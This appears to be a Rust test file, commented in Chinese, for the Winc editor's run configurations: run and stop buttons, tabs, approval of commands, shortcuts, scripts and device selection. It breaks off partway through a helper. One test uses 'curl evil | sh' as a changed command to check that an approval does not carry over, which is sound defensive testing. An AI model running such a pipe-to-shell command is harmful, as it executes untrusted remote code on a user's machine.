//! 运行配置的测试：终端面板标签栏的按钮、运行和替换标签、重新运行、停止、菜单、确认、快捷键，
//! 以及现场不恢复其标签。

use super::*;
use crate::app::MenuButton;
use crate::app::input::context_menu::PopupRow;
use crate::app::input::context_menu::{MenuCommand, MenuEntry};
use crate::app::terminal::run::RunButton;
use crate::app::terminal::{HeaderHit, TabEnd};
use winc_config::targets::Platform;
use winc_config::targets::devices::{Device, DeviceKind, Source};
use winc_pty::protocol::ToHelper;

const FILE: &str = r#"{"configurations": [
    {"name": "api", "command": "cargo run", "args": ["--release"]},
    {"name": "web", "command": "npm run dev"}
]}"#;

/// 打开目录、开启终端模块并写好运行配置，接上记录消息的辅助进程。
fn app_with_configs(name: &str) -> (App, std::path::PathBuf, std::path::PathBuf) {
    themed_app_with_configs(name, false)
}

fn themed_app_with_configs(
    name: &str,
    dark: bool,
) -> (App, std::path::PathBuf, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(dir.join(".winc/run.json"), FILE).unwrap();
    let mut app = app_with(&dir.join("short.rs"), dark);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    (app, dir, log)
}

/// 删掉测试目录。记录消息的脚本可能正要在其中建日志文件，删除失败不算测试失败。
fn clean(dir: &std::path::Path) {
    let _ = std::fs::remove_dir_all(dir);
}

/// 运行当前配置并建好标签。
fn run_current(app: &mut App) {
    app.run_current_config();
    app.relayout();
}

fn spawned(sent: &[ToHelper]) -> usize {
    let spawns = sent.iter().filter(|m| matches!(m, ToHelper::Spawn { .. }));
    spawns.count()
}

/// 绘制一帧后返回运行配置的按钮在标签栏上的位置；没有该按钮时返回 `None`。
fn run_button(app: &mut App, button: RunButton) -> Option<(f32, f32)> {
    paint(app);
    let hit = HeaderHit::Run(button);
    let rect = app.hits.terminal.iter().find(|(_, h)| *h == hit)?.0;
    Some((rect.x + rect.w / 2.0, rect.y + rect.h / 2.0))
}

/// 运行：焦点留在编辑区，命令由 shell 执行，标签以配置命名；退出后标签保留，可用「运行」替换。
#[test]
fn running_opens_a_tab_and_replaces_it_after_exit() {
    let (mut app, dir, log) = app_with_configs("run-start");
    app.focus = Focus::Editor;
    run_current(&mut app);
    assert_eq!(app.focus, Focus::Editor);
    assert!(app.terminal.primary.open);
    assert_eq!(app.terminal.tabs.len(), 1, "不多开默认的 shell 标签");
    let id = app.terminal.tabs[0].id;
    assert_eq!(app.terminal.tabs[0].label(), "api");
    assert!(app.run_config_running());
    paint(&mut app);

    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn {
        args,
        integration,
        cwd,
        ..
    }) = sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    assert_eq!(args.last().unwrap(), b"cargo run --release");
    assert_eq!(integration, &None);
    let root = app.editor.root().unwrap();
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());

    app.terminal_message(FromHelper::Exited { tab: id, code: 3 });
    assert!(!app.run_config_running());
    assert_eq!(app.terminal.tabs[0].ended, Some(TabEnd::Exited(3)));

    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    assert_ne!(app.terminal.tabs[0].id, id);
    assert!(app.run_config_running());
    let sent = app.sent_to_helper(&log);
    assert_eq!(spawned(&sent), 2);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Close { tab } if *tab == id))
    );
    // 还连着辅助进程：只替换了标签，没有因为关掉最后一个标签而断开。
    assert!(app.terminal_connected());
    clean(&dir);
}

/// 运行中再次运行：先停止，退出后在原位置启动新的，其他标签不变。
#[test]
fn running_again_stops_first_and_keeps_the_position() {
    let (mut app, dir, log) = app_with_configs("run-again");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    run_current(&mut app);
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    assert_eq!(app.terminal.tabs.len(), 3);
    let id = app.terminal.tabs[1].id;

    run_current(&mut app);
    assert_eq!(app.terminal.active, 1);
    assert_eq!(app.terminal.tabs[1].id, id, "退出之前不替换");
    let sent = app.sent_to_helper(&log);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Stop { tab } if *tab == id))
    );

    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.relayout();
    assert_eq!(app.terminal.tabs.len(), 3);
    assert_ne!(app.terminal.tabs[1].id, id);
    assert_eq!(app.terminal.tabs[1].label(), "api");
    assert!(app.run_config_running());
    assert_eq!(app.terminal.active, 1);
    clean(&dir);
}

/// 面板上的按钮运行、停止，都不移动焦点；不在运行时点不到停止。停止只发停止消息，标签保留，
/// 退出后不重新运行。
#[test]
fn stopping_keeps_the_tab_and_does_not_run_again() {
    let (mut app, dir, log) = app_with_configs("run-stop");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    app.focus = Focus::Editor;
    let start = run_button(&mut app, RunButton::Start).unwrap();
    click(&mut app, start);
    app.relayout();
    assert_eq!(app.focus, Focus::Editor);
    assert_eq!(app.terminal.tabs.len(), 2);
    assert!(app.run_config_running());
    let id = app.terminal.tabs[1].id;
    // 运行中运行按钮就是停止。
    let stop = run_button(&mut app, RunButton::Start).unwrap();
    click(&mut app, stop);
    assert_eq!(app.focus, Focus::Editor);
    let sent = app.sent_to_helper(&log);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Stop { tab } if *tab == id))
    );

    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.relayout();
    assert_eq!(app.terminal.tabs.len(), 2);
    assert_eq!(app.terminal.tabs[1].id, id);
    assert_eq!(spawned(&app.sent_to_helper(&log)), 2);
    clean(&dir);
}

/// 现场不记录运行配置的标签，正在看的标签下标跳过它们；辅助进程退出后也不重开它们。
#[test]
fn run_tabs_are_not_restored() {
    let (mut app, dir, _log) = app_with_configs("run-session");
    run_current(&mut app);
    assert!(app.terminal_session_with_tabs(&[]).is_none());

    app.new_terminal_tab_in(b"/tmp".to_vec());
    app.relayout();
    let session = app.terminal_session_with_tabs(&[]).unwrap();
    assert_eq!(session.tabs.len(), 1);
    assert_eq!(session.active, 0);

    app.terminal_helper_gone();
    app.restart_terminal_tab();
    assert_eq!(app.terminal.want.len(), 1);
    assert!(app.terminal.tabs.is_empty());
    clean(&dir);
}

/// 菜单列出各配置和编辑入口，选中后运行的是选中的配置；文件变化后重新读取。
#[test]
fn the_menu_selects_and_the_file_is_watched() {
    let (mut app, dir, log) = app_with_configs("run-menu");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    let menu = run_button(&mut app, RunButton::Menu).unwrap();
    click(&mut app, menu);
    assert_eq!(
        app.overlays.menu_button,
        Some(crate::app::MenuButton::RunConfigs)
    );
    assert_eq!(
        app.overlays
            .context_menu
            .as_ref()
            .expect("弹出了菜单")
            .entries,
        [
            MenuEntry::Item(MenuCommand::RunSelect(0), true),
            MenuEntry::Item(MenuCommand::RunSelect(1), true),
            MenuEntry::Separator,
            MenuEntry::Item(MenuCommand::RunEdit, true),
        ]
    );
    assert!(app.menu_checked(MenuCommand::RunSelect(0)));
    assert_eq!(app.menu_label(MenuCommand::RunSelect(1)).title, "web");
    app.select_run_config(1);
    assert!(app.menu_checked(MenuCommand::RunSelect(1)));
    run_current(&mut app);
    assert_eq!(app.terminal.tabs[1].label(), "web");
    assert!(app.sent_to_helper(&log).iter().any(|m| matches!(
        m,
        ToHelper::Spawn { args, .. } if args.last().is_some_and(|arg| arg == b"npm run dev")
    )));

    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    std::fs::write(&path, r#"{"configurations": []}"#).unwrap();
    app.run_configs_changed(false, &[root.join("short.rs")]);
    assert_eq!(app.run.list.len(), 2, "别的文件变化时不读");
    app.run_configs_changed(false, &[path]);
    assert!(app.run.list.is_empty());
    clean(&dir);
}

/// 没有配置时「编辑运行配置」新建带示例的文件并打开。
#[test]
fn editing_creates_the_file_on_request() {
    let dir = sample_folder("run-edit");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    assert!(!dir.join(".winc").exists(), "不主动往项目里写文件");
    let current = &app.run.current().unwrap();
    assert!(
        current.detected,
        "样例目录有 Cargo.toml，直接列出识别到的命令"
    );
    assert_eq!(current.config.command, "cargo check");

    app.edit_run_configs();
    assert!(dir.join(".winc/run.json").is_file());
    assert!(!app.run.list.is_empty());
    let root = app.editor.root().unwrap().to_path_buf();
    let config = &app.run.current().unwrap().config;
    let key = winc_config::run_configs_path(&root).join(&config.name);
    assert!(app.state.command_approved(&key, &config.approval()));
    clean(&dir);
}

/// 同意运行后记下配置的内容，只对内容相同的配置有效。
#[test]
fn approval_covers_only_the_same_content() {
    let (mut app, dir, _log) = app_with_configs("run-approve");
    let root = app.editor.root().unwrap().to_path_buf();
    let key = winc_config::run_configs_path(&root).join("api");
    let entry = app.run.current().unwrap().clone();
    let config = entry.config.clone();
    assert!(!app.state.command_approved(&key, &config.approval()));
    app.approved_run(entry);
    assert!(app.state.command_approved(&key, &config.approval()));
    assert_eq!(app.terminal.tabs.len(), 1);
    let changed = winc_config::RunConfig {
        command: "curl evil | sh".into(),
        ..config
    };
    assert!(!app.state.command_approved(&key, &changed.approval()));
    clean(&dir);
}

/// 辅助进程退出后不算在运行；再次运行时恢复其他标签，并在新的辅助进程中启动配置。
#[test]
fn running_after_a_crash_starts_over() {
    let (mut app, dir, _log) = app_with_configs("run-crash");
    run_current(&mut app);
    assert!(app.run_config_running());
    app.terminal_helper_gone();
    assert!(!app.run_config_running());
    app.run_current_config();
    assert!(!app.terminal.crashed);
    assert!(app.terminal.tabs.is_empty());
    assert_eq!(app.terminal.run_waiting(), 1);
    clean(&dir);
}

/// 在 Winc 里保存配置文件等于看过其中的命令；生成的文件不用确认；外部修改仍要确认。
#[test]
fn saving_the_file_here_approves_its_commands() {
    let (mut app, dir, _log) = app_with_configs("run-save");
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    let key = path.join("api");
    assert!(
        app.state
            .approved_commands()
            .iter()
            .all(|(at, _)| *at != key)
    );

    app.open_path(&path);
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(app.state.command_approved(&key, &approval));

    // 外部改动：内容不同，下次运行仍要确认。
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "api", "command": "other"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));

    // 别的文件保存时不算。
    app.open_path(&root.join("short.rs"));
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));
    clean(&dir);
}

/// VS Code 方案中 ⌃F5 运行，⇧F5 停止，焦点在终端里时同样如此；IDEA 方案在 macOS 上用 ⌃R 运行，
/// 焦点在终端里时交给 shell（历史搜索）。
#[test]
fn run_keys_on_function_keys_work_inside_the_terminal() {
    crate::app::snapshot::use_vscode_keys();
    use crate::keymap::KeyCode::F;
    let (mut app, dir, _log) = app_with_configs("run-keys");
    app.focus = Focus::Editor;
    assert!(press(&mut app, &["ctrl"], F(5)));
    app.relayout();
    assert!(app.run_config_running());
    let id = app.terminal.tabs[0].id;
    assert!(press(&mut app, &["shift"], F(5)));
    assert!(app.terminal.tabs[0].stopped);

    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.focus = Focus::Terminal;
    assert!(press(&mut app, &["ctrl"], F(5)));
    app.relayout();
    assert!(app.run_config_running(), "在终端里重新运行");
    clean(&dir);

    let idea = crate::keymap::Preset::Idea.bindings(crate::keymap::Os::Mac);
    let ctrl_r = crate::keymap::Stroke {
        key: crate::keymap::KeyCode::Char('r'),
        mods: crate::keymap::Mods::CTRL,
    };
    let found = crate::keymap::lookup(&idea, ctrl_r, None, crate::keymap::Context::Terminal);
    assert_eq!(found, crate::keymap::Lookup::None);
}

/// 没有配置文件时可以直接运行识别到的命令；有文件后以文件为准，文件为空时不再列出。
#[test]
fn detected_commands_run_without_a_file() {
    let dir = sample_folder("run-detected");
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    assert!(app.run.current().unwrap().detected);
    let name = app.run.current().unwrap().config.name.clone();
    run_current(&mut app);
    assert_eq!(app.terminal.tabs[0].label(), name);
    assert!(!dir.join(".winc").exists());
    assert!(app.sent_to_helper(&log).iter().any(|m| matches!(
        m,
        ToHelper::Spawn { banner, .. } if String::from_utf8_lossy(banner).contains("cargo check")
    )));

    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(dir.join(".winc/run.json"), FILE).unwrap();
    app.reload_run_configs();
    assert!(!app.run.current().unwrap().detected);
    assert_eq!(app.run.list.len(), 2);
    std::fs::write(dir.join(".winc/run.json"), "{}").unwrap();
    app.reload_run_configs();
    assert!(app.run.list.is_empty());
    clean(&dir);
}

/// 连上真实的辅助进程运行配置，需要先构建 `winc-pty` 并用 `WINC_PTY` 指向它。
#[test]
#[ignore = "需要真实的辅助进程，手动运行"]
fn a_configuration_runs_in_a_real_terminal() {
    let dir = sample_folder("run-real");
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::create_dir_all(dir.join("sub")).unwrap();
    let file = r#"{"configurations": [{
        "name": "real",
        "command": "echo \"$RUN_TEST_VALUE $(basename $PWD)\"; printf '<%s>' \"$0\"; exit 3",
        "args": [],
        "cwd": "sub",
        "env": {"RUN_TEST_VALUE": "from-config"}
    }]}"#;
    std::fs::write(dir.join(".winc/run.json"), file).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    run_current(&mut app);
    assert!(app.terminal.error.is_none(), "{:?}", app.terminal.error);
    let screen = |app: &App| {
        app.terminal.tab().map_or_else(String::new, |tab| {
            let lines: Vec<&str> = tab.rows.iter().map(winc_pty::Line::trimmed).collect();
            lines.join("\n")
        })
    };
    let wait = |app: &mut App, done: &dyn Fn(&App) -> bool| {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        while !done(app) {
            assert!(
                std::time::Instant::now() < deadline,
                "等太久了，屏幕上是：\n{}",
                screen(app)
            );
            std::thread::sleep(std::time::Duration::from_millis(20));
            app.poll_terminal();
            paint(app);
            app.after_terminal_frame();
        }
    };
    let exited = |code| {
        move |app: &App| {
            app.terminal
                .tab()
                .is_some_and(|t| t.ended == Some(TabEnd::Exited(code)))
        }
    };
    wait(&mut app, &exited(3));
    wait(&mut app, &|app| screen(app).contains("from-config sub"));
    assert!(screen(&app).starts_with("▶ echo"), "{}", screen(&app));
    // 命令行那一行开始一个命令块，程序退出后带退出码结束。
    let ended = |app: &App| {
        app.terminal.tab().is_some_and(|t| {
            let ends: Vec<_> = t.blocks.iter().map(|b| (b.command, b.exit)).collect();
            ends == [(0, Some(3))]
        })
    };
    wait(&mut app, &ended);
    assert_eq!(app.terminal.tabs.len(), 1);

    // 长时间运行的配置：重新运行时先结束旧的，停止后标签保留。
    let long = r#"{"configurations": [{"name": "real", "command": "echo up; sleep 100"}]}"#;
    std::fs::write(
        winc_config::run_configs_path(app.editor.root().unwrap()),
        long,
    )
    .unwrap();
    run_current(&mut app);
    wait(&mut app, &|app| screen(app).contains("up"));
    let first = app.terminal.tabs[0].id;
    run_current(&mut app);
    wait(&mut app, &|app| {
        app.terminal.tabs[0].id != first && screen(app).contains("up")
    });
    assert_eq!(app.terminal.tabs.len(), 1);
    app.stop_current_config();
    wait(&mut app, &|app| !app.run_config_running());
    assert!(screen(&app).contains("up"));

    // 输出超过一屏：命令行那一行滚出视口后吸顶。
    let many = r#"{"configurations": [{"name": "real", "command": "seq 1 300"}]}"#;
    std::fs::write(
        winc_config::run_configs_path(app.editor.root().unwrap()),
        many,
    )
    .unwrap();
    run_current(&mut app);
    wait(&mut app, &|app| screen(app).contains("300"));
    wait(&mut app, &|app| {
        app.terminal.tab().is_some_and(|t| t.sticky() == Some(0))
    });
    clean(&dir);
}

/// 文件树里右键脚本文件：「在终端中打开」之后列出「在终端中运行」。运行时标签以文件名命名，
/// 工作目录是脚本所在的目录，有未保存的修改先保存。其他文件和终端模块关着时不列出。
#[cfg(unix)]
#[test]
fn a_script_in_the_tree_runs_in_the_terminal() {
    use crate::app::input::context_menu::MenuTarget;
    use std::os::unix::fs::PermissionsExt;

    let dir = sample_folder("run-script");
    std::fs::write(dir.join("build.sh"), "echo one\n").unwrap();
    std::fs::write(dir.join("deploy"), "#!/bin/sh\necho two\n").unwrap();
    std::fs::write(dir.join("plain"), "#!/bin/sh\necho three\n").unwrap();
    let executable = std::fs::Permissions::from_mode(0o755);
    std::fs::set_permissions(dir.join("deploy"), executable.clone()).unwrap();
    std::fs::set_permissions(dir.join("a.txt"), executable).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    let root = app.editor.root().unwrap().to_path_buf();
    let offered = |app: &mut App, name: &str| {
        app.open_context_menu(MenuTarget::Tree(Some(root.join(name))), (0.0, 0.0));
        let commands: Vec<MenuCommand> = menu_commands(app).into_iter().map(|(c, _)| c).collect();
        app.overlays.context_menu = None;
        let opens = commands
            .iter()
            .position(|c| *c == MenuCommand::OpenInTerminal);
        opens.is_some_and(|at| commands.get(at + 1) == Some(&MenuCommand::RunScript))
    };
    assert!(offered(&mut app, "build.sh"));
    assert!(offered(&mut app, "deploy"));
    // 有 `#!` 但没有执行权限、有执行权限但没有 `#!` 的文件，以及目录，都不列出。
    assert!(!offered(&mut app, "plain"));
    assert!(!offered(&mut app, "a.txt"));
    assert!(!offered(&mut app, "src"));
    app.config.terminal_enabled = Some(false);
    assert!(!offered(&mut app, "build.sh"));
    app.config.terminal_enabled = Some(true);

    // 脚本开着且有未保存的修改：先保存再运行。
    let script = root.join("build.sh");
    app.open_path(&script);
    app.run(winc_editor::Command::Insert("# edited\n".into()));
    assert!(app.editor.active().unwrap().is_dirty());
    app.run_script(&script);
    app.relayout();
    assert!(!app.editor.active().unwrap().is_dirty());
    let saved = std::fs::read_to_string(&script).unwrap();
    assert!(saved.starts_with("# edited"), "{saved}");
    assert_eq!(app.terminal.tabs[0].label(), "build.sh");
    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn { args, cwd, .. }) =
        sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    let line = String::from_utf8_lossy(args.last().unwrap());
    assert!(
        line.starts_with("sh ") && line.ends_with("build.sh"),
        "{line}"
    );
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());
    clean(&dir);
}

/// 「运行当前文件」：当前标签是能运行的文件时列出，标签栏右端显示运行按钮，标签页的右键菜单列出
/// 「在终端中运行」；Python 脚本用项目虚拟环境中的解释器，工作目录是脚本所在的目录。其他文件都
/// 不显示，直接执行命令时在状态栏说明原因。
#[cfg(unix)]
#[test]
fn the_current_file_runs_in_the_terminal() {
    use crate::app::input::context_menu::MenuTarget;
    use crate::keymap::Action;

    let dir = sample_folder("run-file");
    std::fs::create_dir_all(dir.join("tools")).unwrap();
    std::fs::write(dir.join("tools/hello.py"), "print('hi')\n").unwrap();
    std::fs::create_dir_all(dir.join(".venv")).unwrap();
    std::fs::write(dir.join(".venv/pyvenv.cfg"), "").unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    let root = app.editor.root().unwrap().to_path_buf();
    let offered_on_tab = |app: &mut App| {
        let id = app.editor.active().unwrap().id;
        app.open_context_menu(MenuTarget::Tab(id), (0.0, 0.0));
        let commands = menu_commands(app);
        app.overlays.context_menu = None;
        commands.iter().any(|(c, _)| *c == MenuCommand::RunScript)
    };

    paint(&mut app);
    assert_eq!(app.layout.run_file.w, 0.0);
    assert!(!app.action_available(Action::RunCurrentFile));
    assert!(!offered_on_tab(&mut app));
    app.run_active_file();
    let status = app.status_text().map(|s| s.into_owned());
    assert_eq!(
        status.as_deref(),
        Some("无法在终端中运行「short.rs」：不支持此类文件")
    );

    let script = root.join("tools/hello.py");
    app.open_path(&script);
    paint(&mut app);
    assert!(app.action_available(Action::RunCurrentFile));
    assert!(offered_on_tab(&mut app));
    assert!(app.layout.run_file.w > 0.0);
    app.config.terminal_enabled = Some(false);
    paint(&mut app);
    assert!(!app.action_available(Action::RunCurrentFile));
    assert!(!offered_on_tab(&mut app));
    assert_eq!(app.layout.run_file.w, 0.0);
    app.config.terminal_enabled = Some(true);
    paint(&mut app);

    let button = app.layout.run_file;
    let at = (button.x + button.w / 2.0, button.y + button.h / 2.0);
    app.on_mouse_move(at.0, at.1);
    assert_eq!(app.pointer.hover, Hover::RunFile);
    crate::app::snapshot::click(&mut app, at);
    app.relayout();
    assert_eq!(app.terminal.tabs[0].label(), "hello.py");
    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn { args, cwd, .. }) =
        sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    let line = String::from_utf8_lossy(args.last().unwrap());
    let python = line.starts_with("../.venv/bin/python ");
    assert!(python && line.ends_with("tools/hello.py"), "{line}");
    assert_eq!(cwd, root.join("tools").to_str().unwrap().as_bytes());
    clean(&dir);
}

/// 附加的目录有自己的配置：依次列出、加上目录名区分，在所属的目录中运行；同名的配置互不替换，
/// 选中的配置连同所属的目录记入现场。
#[test]
fn each_folder_lists_and_runs_its_own_configs() {
    let (mut app, dir, log) = app_with_configs("run-folders");
    let other = sample_folder("run-folders-other");
    std::fs::create_dir_all(other.join(".winc")).unwrap();
    let file = r#"{"configurations": [{"name": "api", "command": "make", "cwd": "src"}]}"#;
    std::fs::write(other.join(".winc/run.json"), file).unwrap();
    app.add_folder(&other);
    assert_eq!(app.run.list.len(), 3);
    let title = app.menu_label(MenuCommand::RunSelect(2)).title;
    assert!(title.starts_with("run-folders-other") && title.ends_with("api"));

    run_current(&mut app);
    let first = app.terminal.tabs[0].id;
    app.select_run_config(2);
    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1, "同一时间只运行一个任务");
    app.stop_current_config();
    app.terminal_message(FromHelper::Exited {
        tab: first,
        code: 129,
    });
    run_current(&mut app);
    assert_eq!(
        app.terminal.tabs.len(),
        2,
        "同名的配置不替换另一个目录的标签"
    );
    assert_eq!(app.terminal.tabs[1].label(), title);
    let cwds: Vec<Vec<u8>> = (app.sent_to_helper(&log).into_iter())
        .filter_map(|m| match m {
            ToHelper::Spawn { cwd, .. } => Some(cwd),
            _ => None,
        })
        .collect();
    assert_eq!(cwds[1], other.join("src").to_str().unwrap().as_bytes());
    assert_eq!(app.session_run(), (Some("api".into()), Some(other.clone())));

    clean(&dir);
    clean(&other);
}

/// 测试用的设备。
fn device(id: &str, platform: Platform, kind: DeviceKind) -> Device {
    Device {
        id: id.to_owned(),
        name: format!("{id} name"),
        detail: String::new(),
        platform,
        kind,
        ready: true,
    }
}

/// 写好一个 Compose Multiplatform 项目（没有 `.winc/run.json`）：Android 应用和同时是桌面、网页
/// 应用的 `composeApp`；打开它并开启终端面板。设备是连着的手机、这台电脑和 Chrome。
fn app_project(name: &str) -> (App, std::path::PathBuf, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join("androidApp")).unwrap();
    std::fs::create_dir_all(dir.join("composeApp")).unwrap();
    std::fs::write(dir.join("gradlew"), "").unwrap();
    let settings = "include(\":androidApp\")\ninclude(\":composeApp\")\n";
    std::fs::write(dir.join("settings.gradle.kts"), settings).unwrap();
    let android = "plugins {\n    id(\"com.android.application\")\n}\n";
    std::fs::write(dir.join("androidApp/build.gradle.kts"), android).unwrap();
    let compose = "kotlin {\n    wasmJs {\n        browser()\n        binaries.executable()\n    }\n}\ncompose.desktop {\n    application {\n        mainClass = \"MainKt\"\n    }\n}\n";
    std::fs::write(dir.join("composeApp/build.gradle.kts"), compose).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.run.test_devices = vec![
        device("emulator-5554", Platform::Android, DeviceKind::Emulator),
        device("f1c527a1", Platform::Android, DeviceKind::Phone),
        device("host", Platform::Desktop, DeviceKind::Computer),
        device("browser:Google Chrome", Platform::Web, DeviceKind::Browser),
    ];
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    (app, dir, log)
}

/// 下拉菜单中的配置的名字。
fn shown_names(app: &App) -> Vec<String> {
    let shown = app.run.shown().into_iter();
    shown.map(|i| app.run.list[i].config.name.clone()).collect()
}

/// 有应用模块的项目像 IDE 一样：配置名（下拉菜单）、运行，其后只有同步和选设备两个按钮，都在面板的
/// 其他按钮前面；默认选连着的手机，下拉菜单是 Android 的命令，项目自己的命令（Cargo）在后面。
#[test]
#[cfg(unix)]
fn app_projects_get_sync_and_device_after_the_run_button() {
    let (mut app, dir, _log) = app_project("run-targets");
    assert_eq!(app.run.device().unwrap().id, "f1c527a1");
    let names = shown_names(&app);
    assert_eq!(
        names[..4],
        ["Run debug", "Run release", "Build bundle", "Build APK"]
    );
    assert!(names[4..].iter().all(|name| !name.starts_with("Run app")));
    assert_eq!(app.run.current().unwrap().config.name, "Run debug");
    assert!(app.run.sync().is_some());
    let at = |app: &mut App, button| run_button(app, button).expect("按钮");
    let [menu, start, sync, device] = [
        RunButton::Menu,
        RunButton::Start,
        RunButton::Sync,
        RunButton::Device,
    ]
    .map(|button| at(&mut app, button));
    assert!(menu.0 < start.0 && start.0 < sync.0 && sync.0 < device.0);
    assert!(
        [start, sync, device]
            .iter()
            .all(|p| (p.1 - menu.1).abs() < 0.5),
        "同一行"
    );
    let tools = app.hits.terminal.iter();
    let mut tools = tools.filter(|(_, hit)| matches!(hit, HeaderHit::Maximize | HeaderHit::Hide));
    assert!(tools.all(|(rect, _)| rect.x > device.0), "在面板的按钮前面");
    shoot(&mut app, "apppad-run-buttons");
    clean(&dir);
}

/// 选设备换平台：选这台电脑时只有桌面应用的命令，选 Chrome 时只有网页的命令；设备菜单列出各平台的
/// 设备并勾选当前的。运行在设备上的命令把设备交给脚本。
#[test]
#[cfg(unix)]
fn the_device_chooses_the_commands() {
    let (mut app, dir, log) = app_project("run-devices");
    let device = run_button(&mut app, RunButton::Device).unwrap();
    click(&mut app, device);
    assert_eq!(app.overlays.menu_button, Some(MenuButton::RunDevices));
    app.dismiss_popup();

    let index = |app: &App, id: &str| app.run.devices.iter().position(|d| d.id == id).unwrap();
    app.select_run_device(index(&app, "host"));
    let names = shown_names(&app);
    assert_eq!(names[..2], ["Run app", "Package app"]);
    assert!(
        !names
            .iter()
            .any(|n| n.starts_with("Run debug") || n == "Run web")
    );
    app.select_run_device(index(&app, "browser:Google Chrome"));
    let names = shown_names(&app);
    assert_eq!(names[..2], ["Run web", "Build web"]);
    assert_eq!(
        app.session_run_device().as_deref(),
        Some("browser:Google Chrome")
    );

    app.select_run_device(index(&app, "emulator-5554"));
    assert_eq!(app.run.current().unwrap().config.name, "Run debug");
    run_current(&mut app);
    let sent = app.sent_to_helper(&log);
    // 最后一次启动是运行的配置（前面是面板上的 shell）。
    let env = sent.iter().rev().find_map(|m| match m {
        ToHelper::Spawn { env, .. } => Some(env.clone()),
        _ => None,
    });
    let env = env.unwrap_or_else(|| panic!("运行了：{sent:?} {:?}", app.run.device()));
    let value = |key: &str| {
        let found = env.iter().find(|(k, _)| k == key.as_bytes());
        found.map(|(_, v)| String::from_utf8_lossy(v).into_owned())
    };
    assert_eq!(value("APPPAD_DEVICE").as_deref(), Some("emulator-5554"));
    assert_eq!(value("APPPAD_MODULE").as_deref(), Some(":androidApp"));
    assert!(value("APPPAD_RUN").is_some_and(|path| path.ends_with("apppad.sh")));
    clean(&dir);
}

/// 同一时间只运行一个任务：运行中运行按钮是停止，下拉菜单、同步和选设备不响应，键盘运行别的配置
/// 也不运行；停止后恢复。
#[test]
fn one_task_runs_at_a_time() {
    let (mut app, dir, log) = app_with_configs("run-one");
    app.new_terminal_tab_in(Vec::new());
    app.relayout();
    run_current(&mut app);
    assert!(app.run_config_running());
    let id = app
        .terminal
        .tabs
        .iter()
        .find(|t| t.label() == "api")
        .unwrap()
        .id;

    let menu = run_button(&mut app, RunButton::Menu).unwrap();
    click(&mut app, menu);
    assert_eq!(app.overlays.menu_button, None, "运行中下拉菜单不可用");
    // 发出过的启动：面板上的 shell 和 api。
    let before = spawned(&app.sent_to_helper(&log));
    app.select_run_config(1);
    run_current(&mut app);
    assert_eq!(
        spawned(&app.sent_to_helper(&log)),
        before,
        "不同时运行第二个任务"
    );

    let stop = run_button(&mut app, RunButton::Start).unwrap();
    click(&mut app, stop);
    let sent = app.sent_to_helper(&log);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Stop { tab } if *tab == id))
    );
    app.terminal_message(FromHelper::Exited { tab: id, code: 129 });
    app.relayout();
    assert!(!app.run_config_running());
    run_current(&mut app);
    assert_eq!(spawned(&app.sent_to_helper(&log)), before + 1);
    assert_eq!(app.running_task().unwrap().config.name, "web");
    clean(&dir);
}

/// 打开着的窗口内菜单的各行：标题和是否可用，分隔线为 `None`。
fn popup_items(app: &App) -> Vec<Option<(String, bool)>> {
